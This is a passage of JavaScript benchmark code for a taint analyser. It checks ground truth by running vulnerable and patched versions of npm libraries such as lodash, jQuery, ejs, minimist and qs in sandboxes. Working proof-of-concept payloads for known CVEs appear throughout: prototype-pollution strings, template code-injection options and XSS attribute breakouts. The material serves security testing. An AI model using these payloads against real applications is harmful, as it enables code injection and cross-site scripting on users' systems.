    },
    appJs: 'const http = require("http"); const serveStatic = require("serve-static"); const serve = serveStatic("/srv/public"); http.createServer((req, res) => { serve(req, res, () => { res.statusCode = 404; res.end("Not Found"); }); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.prop === 'end.arg0' &&
        f.sink.location && f.sink.location.file === 'node_modules/serve-static/index.js'
      );
      return hit ? null : 'expected Node SSR HTML XSS flow in serve-static 1.15.0 directory redirect <a href> (CVE-2024-43800)';
    },
  },
  {
    id: 'cve-node-serve-static-1.16.0-patch',
    mode: 'node-cjs',
    pkgName: 'serve-static',
    bundle: 'cve-ab/serve-static-1.16.0.js',
    deps: {
      send: 'cve-ab/send-0.19.0.js',
      parseurl: 'cve-ab/parseurl-1.3.3.js',
    },
    depDirs: {
      'node_modules': 'cve-ab/send-deps',
    },
    appJs: 'const http = require("http"); const serveStatic = require("serve-static"); const serve = serveStatic("/srv/public"); http.createServer((req, res) => { serve(req, res, () => { res.statusCode = 404; res.end("Not Found"); }); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const ended = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/serve-static/index.js' &&
        c.callee && c.callee.typeName === 'NodeServerResponse' && c.callee.methodName === 'end'
      );
      return ended ? null : 'serve-static 1.16.0 did not reach NodeServerResponse.end(doc) inside redirect listener (vacuous)';
    },
  },
];

// ---------------------------------------------------------------------------
// 5. Empirical V8 differential ground-truth oracle (isolated vm.Context)
// ---------------------------------------------------------------------------
//
// Proves ground truth empirically by executing each vulnerable/patched pure-JS
// snippet or minified CVE A/B bundle in a fresh V8 `vm.Context` with a concrete
// adversarial payload, ensuring benchmark labels reflect actual ECMAScript
// runtime exploitability rather than assumption-based guesswork.

function runCoreCaseInVm(caseId, searchQuery) {
  const entry = FLOW_CASES.find(c => c.id === caseId);
  if (!entry || typeof entry.code !== 'string') {
    throw new Error('core case not found: ' + caseId);
  }
  const outEl = { innerHTML: '', textContent: '' };
  const sandbox = {
    console: { log() {}, warn() {}, error() {} },
    location: { search: searchQuery, hash: '', origin: 'https://example.com', href: 'https://example.com/' + searchQuery },
    URL,
    URLSearchParams,
    document: {
      getElementById: () => outEl,
    },
  };
  sandbox.window = sandbox;
  sandbox.self = sandbox;
  const ctx = vm.createContext(sandbox);
  let threw = false;
  try {
    vm.runInContext(entry.code, ctx, { filename: caseId + '.js', timeout: 2000 });
  } catch (e) {
    threw = true;
  }
  return { innerHTML: outEl.innerHTML, textContent: outEl.textContent, threw };
}

const CORE_ORACLE_PAIRS = [
  {
    id: 'oracle-core-pp-deep-extend',
    run() {
      const q = '?p=' + encodeURIComponent('{"__proto__":{"polluted":"<img src=x>"}}');
      const v = runCoreCaseInVm('pp-deep-extend-vuln', q);
      const p = runCoreCaseInVm('pp-deep-extend-patched', q);
      if (v.innerHTML !== '<img src=x>') return 'expected pp-deep-extend-vuln to pollute Object.prototype in V8';
      if (p.innerHTML !== '') return 'expected pp-deep-extend-patched to block prototype pollution in V8';
      return null;
    },
  },
  {
    id: 'oracle-core-pp-set-path',
    run() {
      const q = '?path=__proto__.polluted&val=' + encodeURIComponent('<img src=x>');
      const v = runCoreCaseInVm('pp-set-path-vuln', q);
      const p = runCoreCaseInVm('pp-set-path-patched', q);
      if (v.innerHTML !== '<img src=x>') return 'expected pp-set-path-vuln to pollute Object.prototype in V8';
      if (p.innerHTML !== '') return 'expected pp-set-path-patched to block prototype pollution in V8';
      return null;
    },
  },
  {
    id: 'oracle-core-pp-minified-isplainobject',
    run() {
      const q = '?p=' + encodeURIComponent('{"__proto__":{"polluted":"<img src=x>"}}');
      const v = runCoreCaseInVm('pp-minified-isplainobject-vuln', q);
      const p = runCoreCaseInVm('pp-minified-isplainobject-patched', q);
      if (v.innerHTML !== '<img src=x>') return 'expected pp-minified-isplainobject-vuln to pollute Object.prototype in V8';
      if (p.innerHTML !== '') return 'expected pp-minified-isplainobject-patched to block prototype pollution in V8';
      return null;
    },
  },
  {
    id: 'oracle-core-pp-guards',
    run() {
      const q = '?k1=__proto__&k2=polluted&val=' + encodeURIComponent('<img src=x>');
      const r1 = runCoreCaseInVm('pp-reflect-proto-guard-patched', q);
      const r2 = runCoreCaseInVm('pp-null-proto-dict-patched', q);
      if (!r1.threw || r1.innerHTML !== '') return 'expected pp-reflect-proto-guard-patched to throw and block pollution in V8';
      if (r2.innerHTML !== '') return 'expected pp-null-proto-dict-patched to block pollution in V8';
      return null;
    },
  },
];

function runBundleInFreshVm(cacheDir, relFile, harnessCode, cjsFactoryMode) {
  const code = fs.readFileSync(path.join(cacheDir, relFile), 'utf8');
  const sandbox = cjsFactoryMode
    ? { console: { log() {}, warn() {}, error() {} }, module: { exports: {} } }
    : { console: { log() {}, warn() {}, error() {} }, setTimeout() {}, clearTimeout() {} };
  if (cjsFactoryMode) {
    sandbox.exports = sandbox.module.exports;
  } else {
    sandbox.window = sandbox;
    sandbox.self = sandbox;
    sandbox.globalThis = sandbox;
  }
  const ctx = vm.createContext(sandbox);
  vm.runInContext(code, ctx, { filename: path.basename(relFile), timeout: 3000 });
  return vm.runInContext(harnessCode, ctx, { filename: 'oracle.js', timeout: 3000 });
}

const JQUERY_VM_DOM_SHIM = `
  var mkEl = function(tag) {
    return {
      nodeType: 1, nodeName: (tag || 'DIV').toUpperCase(), style: {}, childNodes: [],
      get firstChild() { return this.childNodes[0] || null; },
      get lastChild() { return this.childNodes[this.childNodes.length - 1] || null; },
      ownerDocument: null, parentNode: null, value: '', checked: false, selected: false,
      set innerHTML(s) { var c = mkEl('INPUT'); c.checked = true; this.childNodes = [c]; },
      get innerHTML() { return ''; },
      setAttribute() {}, getAttribute() { return null; }, removeAttribute() {},
      getAttributeNode() { return null; },
      getElementsByTagName() { return []; }, querySelectorAll() { return []; },
      matches() { return false; },
      appendChild(c) { c.parentNode = this; this.childNodes.push(c); return c; },
      removeChild(c) { return c; },
      cloneNode() { var cl = mkEl(tag); cl.childNodes = this.childNodes.map(c => c.cloneNode()); return cl; },
      addEventListener() {}, removeEventListener() {},
      compareDocumentPosition() { return 0; },
    };
  };
  var doc = {
    nodeType: 9, nodeName: '#document', readyState: 'complete',
    documentElement: mkEl('HTML'), head: mkEl('HEAD'), body: mkEl('BODY'),
    createElement(t) { var e = mkEl(t); e.ownerDocument = doc; return e; },
    createDocumentFragment() { var e = mkEl('#document-fragment'); e.nodeType = 11; e.ownerDocument = doc; return e; },
    createComment() { var e = mkEl('#comment'); e.nodeType = 8; e.ownerDocument = doc; return e; },
    createTextNode() { var e = mkEl('#text'); e.nodeType = 3; e.ownerDocument = doc; return e; },
    getElementsByTagName() { return []; }, getElementById() { return null; }, addEventListener() {},
  };
  doc.implementation = { createHTMLDocument() { return doc; } };
  doc.documentElement.ownerDocument = doc;
  var win = { document: doc, location: { href: 'https://example.com/' }, navigator: { userAgent: '' }, setTimeout() {}, clearTimeout() {} };
  win.window = win;
  var $ = module.exports(win);
`;

const CORPUS_ORACLE_PAIRS = [
  {
    id: 'oracle-cve-lodash-defaultsDeep',
    bundles: ['cve-ab/lodash-4.17.11.min.js', 'cve-ab/lodash-4.17.15.min.js'],
    run(cacheDir) {
      const probe = `
        _.defaultsDeep({}, JSON.parse('{"constructor":{"prototype":{"polluted":"<img src=x>"}}}'));
        ({ polluted: ({}).polluted || null });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, false);
      if (v.polluted !== '<img src=x>') return 'lodash 4.17.11 did not trigger CVE-2019-10744 in V8';
      if (p.polluted !== null) return 'lodash 4.17.15 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-lodash-zipObjectDeep',
    bundles: ['cve-ab/lodash-4.17.15.min.js', 'cve-ab/lodash-4.17.21.min.js'],
    run(cacheDir) {
      const probe = `
        _.zipObjectDeep(['__proto__.polluted'], ['<img src=x>']);
        ({ polluted: ({}).polluted || null });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, false);
      if (v.polluted !== '<img src=x>') return 'lodash 4.17.15 did not trigger CVE-2020-8203 in V8';
      if (p.polluted !== null) return 'lodash 4.17.21 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-lodash-template',
    bundles: ['cve-ab/lodash-4.17.15.min.js', 'cve-ab/lodash-4.17.21.min.js'],
    run(cacheDir) {
      const probe = `
        var __pwned = false, threw = false;
        try {
          var fn = _.template("hello", { variable: "x){__pwned=true};function y(z" });
          fn();
        } catch (e) { threw = true; }
        ({ pwned: __pwned, threw });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, false);
      if (!v.pwned || v.threw) return 'lodash 4.17.15 did not trigger CVE-2021-23337 in V8';
      if (p.pwned || !p.threw) return 'lodash 4.17.21 did not block CVE-2021-23337 in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-underscore-template',
    bundles: ['cve-ab/underscore-1.12.0.min.js', 'cve-ab/underscore-1.12.1.min.js'],
    run(cacheDir) {
      const probe = `
        var __pwned = false, threw = false;
        try {
          var fn = _.template("hello", { variable: "x = (__pwned = true)" });
          fn();
        } catch (e) { threw = true; }
        ({ pwned: __pwned, threw });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, false);
      if (!v.pwned || v.threw) return 'underscore 1.12.0 did not trigger CVE-2021-23358 in V8';
      if (p.pwned || !p.threw) return 'underscore 1.12.1 did not block CVE-2021-23358 in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-jquery-extend',
    bundles: ['cve-ab/jquery-3.3.1.min.js', 'cve-ab/jquery-3.4.1.min.js'],
    run(cacheDir) {
      const probe = JQUERY_VM_DOM_SHIM + `
        $.extend(true, {}, JSON.parse('{"__proto__":{"polluted":"<img src=x>"}}'));
        ({ polluted: ({}).polluted || null });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, true);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, true);
      if (v.polluted !== '<img src=x>') return 'jquery 3.3.1 did not trigger CVE-2019-11358 in V8';
      if (p.polluted !== null) return 'jquery 3.4.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-jquery-htmlPrefilter',
    bundles: ['cve-ab/jquery-3.4.1.min.js', 'cve-ab/jquery-3.5.0.min.js'],
    run(cacheDir) {
      const probe = JQUERY_VM_DOM_SHIM + `
        ({ out: $.htmlPrefilter('<style><style /><img src=x>') });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, true);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, true);
      if (v.out !== '<style><style ></style><img src=x>') return 'jquery 3.4.1 did not expand self-closing <style /> (CVE-2020-11022) in V8';
      if (p.out !== '<style><style /><img src=x>') return 'jquery 3.5.0 unexpectedly rewrote self-closing <style /> in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-qs-proto-override',
    bundles: ['cve-ab/qs-6.10.1.js', 'cve-ab/qs-6.10.3.js'],
    run(cacheDir) {
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], `
        var r = Qs.parse('a[__proto__][x]=<svg>', { allowPrototypes: true });
        var rEnc = Qs.parse('a[__proto__][cmd]=' + encodeURIComponent('x&a[cmd]=PWNED'), { allowPrototypes: true });
        ({ val: r.a && r.a.x, ownX: Object.prototype.hasOwnProperty.call(r.a, 'x'), encCmd: rEnc.a && rEnc.a.cmd });
      `, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], `
        ({
          safe: Qs.parse('msg=safe').msg,
          tainted: Qs.parse('msg=<svg>').msg,
          protoBlocked: (Qs.parse('a[__proto__][x]=<svg>').a || {}).x || null,
          encBlocked: (Qs.parse('a[__proto__][cmd]=' + encodeURIComponent('x&a[cmd]=PWNED'), { allowPrototypes: true }).a || {}).cmd || null,
          unencInjected: (Qs.parse('a[__proto__][cmd]=x&a[cmd]=PWNED', { allowPrototypes: true }).a || {}).cmd || null,
        });
      `, false);
      if (v.val !== '<svg>' || v.ownX || v.encCmd !== 'x&a[cmd]=PWNED') {
        return 'qs 6.10.1 allowPrototypes did not override prototype in V8';
      }
      if (p.safe !== 'safe' || p.tainted !== '<svg>' || p.protoBlocked !== null ||
          p.encBlocked !== null || p.unencInjected !== 'PWNED') {
        return 'qs 6.10.3 parse / parameter-injection behavior diverged in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-immer-applyPatches',
    bundles: ['cve-ab/immer-9.0.5.min.js', 'cve-ab/immer-9.0.6.min.js'],
    run(cacheDir) {
      const probe = `
        var threw = false;
        try {
          immer.enablePatches();
          immer.applyPatches({}, [{ op: "replace", path: [["__proto__"], "polluted"], value: "<svg>" }]);
        } catch (e) { threw = true; }
        ({ polluted: ({}).polluted || null, threw });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, false);
      if (v.polluted !== '<svg>' || v.threw) return 'immer 9.0.5 did not trigger CVE-2021-3757 in V8';
      if (p.polluted !== null || !p.threw) return 'immer 9.0.6 did not block CVE-2021-3757 in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-handlebars-proto-and-stache',
    bundles: ['cve-ab/handlebars-4.5.2.min.js', 'cve-ab/handlebars-4.7.7.min.js'],
    run(cacheDir) {
      const probe = `
        function User() {}
        User.prototype.secret = "<svg onload=1>";
        ({
          protoOut: Handlebars.compile("{{{secret}}}")(new User()),
          tripleOut: Handlebars.compile("{{{name}}}")({ name: "<svg>" }),
          doubleOut: Handlebars.compile("{{name}}")({ name: "<svg>" }),
        });
      `;
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], probe, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], probe, false);
      if (v.protoOut !== '<svg onload=1>') return 'handlebars 4.5.2 did not expose prototype property in V8';
      if (p.protoOut !== '') return 'handlebars 4.7.7 did not block prototype property access in V8';
      if (p.tripleOut !== '<svg>' || p.doubleOut !== '&lt;svg&gt;') {
        return 'handlebars 4.7.7 triple/double stache escaping diverged in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-marked-renderer-image',
    bundles: ['cve-ab/marked-0.3.19.min.js', 'cve-ab/marked-4.3.0.min.js'],
    run(cacheDir) {
      const v = runBundleInFreshVm(cacheDir, this.bundles[0], `
        var r = new marked.Renderer({ sanitize: true });
        ({ html: r.image('x" onerror="alert(1)', '', 'alt') });
      `, false);
      const p = runBundleInFreshVm(cacheDir, this.bundles[1], `
        var r = new marked.Renderer();
        ({ html: r.image('x" onerror="alert(1)', '', 'alt') });
      `, false);
      if (!v.html.includes('onerror="alert(1)"')) {
        return 'marked 0.3.19 did not emit raw attribute breakout in V8';
      }
      if (p.html.includes('" onerror="') || !p.html.includes('%22')) {
        return 'marked 4.3.0 did not percent-encode quote breakout in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-three-fileloader-and-color',
    bundles: ['three.min.js'],
    run(cacheDir) {
      const r = runBundleInFreshVm(cacheDir, this.bundles[0], `
        var parsed = [];
        globalThis.DOMParser = function() {};
        globalThis.DOMParser.prototype.parseFromString = function(s, mime) {
          parsed.push({ s, mime });
          return {};
        };
        var flDoc = new THREE.FileLoader();
        flDoc.setResponseType('document');
        flDoc.load('data:text/html,<img src=x>');
        var flTxt = new THREE.FileLoader();
        flTxt.setResponseType('text');
        flTxt.load('data:text/plain,<img src=x>');
        var hex = new THREE.Color('<img src=x onerror=1>').getHexString();
        var o = new THREE.Object3D();
        o.name = '<img src=x>';
        ({ parsed, hex, objName: o.name, rev: THREE.REVISION });
      `, false);
      if (r.rev !== '128') return 'three.min.js did not initialize REVISION 128 in V8';
      if (r.parsed.length !== 1 || r.parsed[0].s !== '<img src=x>' || r.parsed[0].mime !== 'text/html') {
        return 'THREE.FileLoader document vs text responseType diverged in V8';
      }
      if (!/^[0-9a-f]{6}$/.test(r.hex)) return 'THREE.Color.getHexString() did not return 6-char hex in V8: ' + r.hex;
      if (r.objName !== '<img src=x>') return 'THREE.Object3D#name did not preserve string in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-dot-prop',
    bundles: ['cve-ab/dot-prop-5.1.0.js', 'cve-ab/dot-prop-5.1.1.js', 'cve-ab/is-obj-2.0.0.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const files = {
          'dot-prop': fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8'),
          'is-obj': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-obj-2.0.0.js'), 'utf8'),
        };
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const __files = ${JSON.stringify(files)};
          const __cache = Object.create(null);
          function require(id) {
            if (__cache[id]) return __cache[id].exports;
            const m = { exports: {} };
            __cache[id] = m;
            new Function('require', 'module', 'exports', __files[id])(require, m, m.exports);
            return m.exports;
          }
          const dotProp = require('dot-prop');
          dotProp.set({}, 'a.__proto__.polluted', 'PWNED');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'dot-prop 5.1.0 did not trigger CVE-2020-8116 in V8';
      if (p.polluted !== null) return 'dot-prop 5.1.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-set-value',
    bundles: [
      'cve-ab/set-value-3.0.0.js',
      'cve-ab/set-value-3.0.1.js',
      'cve-ab/is-plain-object-2.0.4.js',
      'cve-ab/isobject-3.0.1.js',
    ],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const files = {
          'set-value': fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8'),
          'is-plain-object': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-plain-object-2.0.4.js'), 'utf8'),
          'isobject': fs.readFileSync(path.join(cacheDir, 'cve-ab/isobject-3.0.1.js'), 'utf8'),
        };
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const __files = ${JSON.stringify(files)};
          const __cache = Object.create(null);
          function require(id) {
            if (__cache[id]) return __cache[id].exports;
            const m = { exports: {} };
            __cache[id] = m;
            new Function('require', 'module', 'exports', __files[id])(require, m, m.exports);
            return m.exports;
          }
          const set = require('set-value');
          set({}, 'a.constructor.prototype.polluted', 'PWNED');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'set-value 3.0.0 did not trigger CVE-2019-10747 in V8';
      if (p.polluted !== null) return 'set-value 3.0.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-ini',
    bundles: ['cve-ab/ini-1.3.5.js', 'cve-ab/ini-1.3.7.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports.parse('[__proto__]\\npolluted=PWNED\\n');
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'ini 1.3.5 did not trigger CVE-2020-7788 in V8';
      if (p.polluted !== null) return 'ini 1.3.7 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-minimist',
    bundles: ['cve-ab/minimist-1.2.5.js', 'cve-ab/minimist-1.2.6.js'],
    run(cacheDir) {
      const runCase = (bundlePath, argv, probeExpr) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports(${JSON.stringify(argv)});
          (${probeExpr}) || null;
        `, ctx, { timeout: 3000 });
      };
      const vectors = [
        { name: 'nested Object.prototype', argv: ['--constructor.prototype.a.b', 'PWNED'], probe: '({}).a && ({}).a.b' },
        { name: 'Boolean.prototype', argv: ['--x', '--x.constructor.prototype.polluted', 'PWNED'], probe: '(true).polluted' },
        { name: 'Function.prototype', argv: ['--constructor.constructor.prototype.polluted', 'PWNED'], probe: '(function(){}).polluted' },
      ];
      for (const vec of vectors) {
        const v = runCase(this.bundles[0], vec.argv, vec.probe);
        const p = runCase(this.bundles[1], vec.argv, vec.probe);
        if (v !== 'PWNED') return 'minimist 1.2.5 did not trigger CVE-2021-44906 (' + vec.name + ') in V8';
        if (p !== null) return 'minimist 1.2.6 unexpectedly polluted (' + vec.name + ') in V8';
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-extend',
    bundles: ['cve-ab/extend-3.0.1.js', 'cve-ab/extend-3.0.2.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports(true, {}, JSON.parse('{"__proto__":{"polluted":"PWNED"}}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'extend 3.0.1 did not trigger CVE-2018-16491 in V8';
      if (p.polluted !== null) return 'extend 3.0.2 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-deep-extend',
    bundles: ['cve-ab/deep-extend-0.5.0.js', 'cve-ab/deep-extend-0.5.1.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console, Buffer });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports({}, JSON.parse('{"__proto__":{"polluted":"PWNED"}}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'deep-extend 0.5.0 did not trigger CVE-2018-3750 in V8';
      if (p.polluted !== null) return 'deep-extend 0.5.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-mixin-deep',
    bundles: [
      'cve-ab/mixin-deep-1.3.1.js',
      'cve-ab/mixin-deep-1.3.2.js',
      'cve-ab/is-extendable-0.1.1.js',
      'cve-ab/for-in-1.0.2.js',
    ],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const mods = {
          'mixin-deep': fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8'),
          'is-extendable': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-extendable-0.1.1.js'), 'utf8'),
          'for-in': fs.readFileSync(path.join(cacheDir, 'cve-ab/for-in-1.0.2.js'), 'utf8'),
        };
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const sources = ${JSON.stringify(mods)};
          const cache = Object.create(null);
          function require(name) {
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', sources[name])(require, m, m.exports);
            return m.exports;
          }
          const mixinDeep = require('mixin-deep');
          mixinDeep({}, JSON.parse('{"constructor":{"prototype":{"polluted":"PWNED"}}}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'mixin-deep 1.3.1 did not trigger CVE-2019-10746 in V8';
      if (p.polluted !== null) return 'mixin-deep 1.3.2 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-ejs',
    bundles: [
      'cve-ab/ejs-3.1.6.js',
      'cve-ab/ejs-utils-3.1.6.js',
      'cve-ab/ejs-3.1.7.js',
      'cve-ab/ejs-utils-3.1.7.js',
    ],
    run(cacheDir) {
      const runPair = (ejsPath, utilsPath, ver) => {
        const ejsSrc = fs.readFileSync(path.join(cacheDir, ejsPath), 'utf8');
        const utilsSrc = fs.readFileSync(path.join(cacheDir, utilsPath), 'utf8');
        const ctx = vm.createContext({ console, process: { env: {}, versions: { node: '22.0.0' } } });
        return vm.runInContext(`
          const sources = {
            './utils': ${JSON.stringify(utilsSrc)},
            '../package.json': JSON.stringify({ name: 'ejs', version: ${JSON.stringify(ver)} }),
          };
          const cache = Object.create(null);
          function require(name) {
            if (name === 'fs') return { existsSync: () => false, readFileSync: () => '' };
            if (name === 'path') return { resolve: (...a) => a.join('/'), dirname: (s) => s, extname: () => '.ejs', join: (...a) => a.join('/') };
            if (name === '../package.json') return JSON.parse(sources[name]);
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', sources[name])(require, m, m.exports);
            return m.exports;
          }
          const m = { exports: {} };
          new Function('require', 'module', 'exports', ${JSON.stringify(ejsSrc)})(require, m, m.exports);
          let threw = null;
          try {
            m.exports.render('<p><%= name %></p>', { name: 'world' }, { outputFunctionName: "x; globalThis.__ejsPwn = 'PWNED';//" });
          } catch (e) {
            threw = String(e && e.message || e);
          }
          ({ pwn: globalThis.__ejsPwn || null, threw });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0], this.bundles[1], '3.1.6');
      const p = runPair(this.bundles[2], this.bundles[3], '3.1.7');
      if (v.pwn !== 'PWNED') return 'ejs 3.1.6 did not trigger CVE-2022-29078 in V8: ' + JSON.stringify(v);
      if (p.pwn !== null || !p.threw || !p.threw.includes('outputFunctionName')) {
        return 'ejs 3.1.7 did not reject outputFunctionName payload in V8: ' + JSON.stringify(p);
      }
      return null;
    },
  },
  {
    id: 'oracle-cve-merge',
    bundles: ['cve-ab/merge-1.2.0.js', 'cve-ab/merge-1.2.1.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          m.exports.recursive({}, JSON.parse('{"__proto__":{"polluted":"PWNED"}}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'merge 1.2.0 did not trigger CVE-2018-16469 in V8';
      if (p.polluted !== null) return 'merge 1.2.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-flat',
    bundles: ['cve-ab/flat-5.0.0.js', 'cve-ab/flat-5.0.1.js', 'cve-ab/is-buffer-2.0.5.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const mods = {
          'flat': fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8'),
          'is-buffer': fs.readFileSync(path.join(cacheDir, 'cve-ab/is-buffer-2.0.5.js'), 'utf8'),
        };
        const ctx = vm.createContext({ console, Buffer });
        return vm.runInContext(`
          const sources = ${JSON.stringify(mods)};
          const cache = Object.create(null);
          function require(name) {
            if (cache[name]) return cache[name].exports;
            const m = { exports: {} };
            cache[name] = m;
            new Function('require', 'module', 'exports', sources[name])(require, m, m.exports);
            return m.exports;
          }
          const flat = require('flat');
          flat.unflatten(JSON.parse('{"__proto__.polluted":"PWNED"}'));
          ({ polluted: ({}).polluted || null });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'flat 5.0.0 did not trigger CVE-2020-36632 in V8';
      if (p.polluted !== null) return 'flat 5.0.1 unexpectedly polluted Object.prototype in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-dot-object',
    bundles: ['cve-ab/dot-object-2.1.2.js', 'cve-ab/dot-object-2.1.3.js'],
    run(cacheDir) {
      const runPair = (bundlePath) => {
        const src = fs.readFileSync(path.join(cacheDir, bundlePath), 'utf8');
        const ctx = vm.createContext({ console });
        return vm.runInContext(`
          const m = { exports: {} };
          new Function('module', 'exports', ${JSON.stringify(src)})(m, m.exports);
          let threw = false;
          try {
            m.exports.str('__proto__.polluted', 'PWNED', {});
          } catch (e) {
            threw = true;
          }
          ({ polluted: ({}).polluted || null, threw });
        `, ctx, { timeout: 3000 });
      };
      const v = runPair(this.bundles[0]);
      const p = runPair(this.bundles[1]);
      if (v.polluted !== 'PWNED') return 'dot-object 2.1.2 did not trigger CVE-2020-28278 in V8';
      if (p.polluted !== null || !p.threw) return 'dot-object 2.1.3 did not reject blacklisted property in V8';
      return null;
    },
  },
  {
    id: 'oracle-cve-hoek',
    bundles: [
      'cve-ab/hoek-4.2.0.js',
      'cve-ab/hoek-escape-4.2.0.js',
      'cve-ab/hoek-4.2.1.js',
      'cve-ab/hoek-escape-4.2.1.js',
    ],
    run(cacheDir) {
      const runPair = (idxPath, escPath) => {
